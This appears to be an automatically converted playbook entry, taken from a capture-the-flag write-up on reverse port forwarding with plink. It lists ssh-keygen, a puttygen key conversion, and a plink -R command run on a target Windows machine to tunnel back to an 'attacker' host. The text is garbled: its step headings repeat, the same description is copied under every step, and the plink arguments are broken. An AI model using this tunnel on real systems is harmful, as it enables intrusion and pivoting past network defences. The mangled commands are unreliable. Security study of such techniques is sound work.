---
id: challenge-port-forwarding-with-plink-310472
name: port forwarding with plink
description: First of all, generate SSH keys. Two keys (public and private) will be generated. Convert the private key for Windows. Run reverse connection using plink.
category: pwn
triggers: [port forwarding with plink, general, unknown, port, forwarding, plink]
tools: [netcat]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-835d3a60b149
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# port forwarding with plink

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-835d3a60b149.json` (`TECH-60B93B920B2ABB9D`)
**Source validation:** `imported`

## When to use

- port forwarding with plink
- general
- Unknown

## Steps

### 1. 2. Run Reverse Connection in Target Machine

First of all, generate SSH keys. Two keys (public and private) will be generated. Convert the private key for Windows. Run reverse connection using plink.

```bash
ssh-keygen
```

### 2. 2. Run Reverse Connection in Target Machine (command 2)

First of all, generate SSH keys. Two keys (public and private) will be generated. Convert the private key for Windows. Run reverse connection using plink.

```bash
puttygen private_key -o private_key.ppk
```

### 3. 2. Run Reverse Connection in Target Machine (command 3)

First of all, generate SSH keys. Two keys (public and private) will be generated. Convert the private key for Windows. Run reverse connection using plink.

```bash
cmd.exe /c echo y | .\plink.exe -R :: attacker@ -i private_key.ppk -N
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
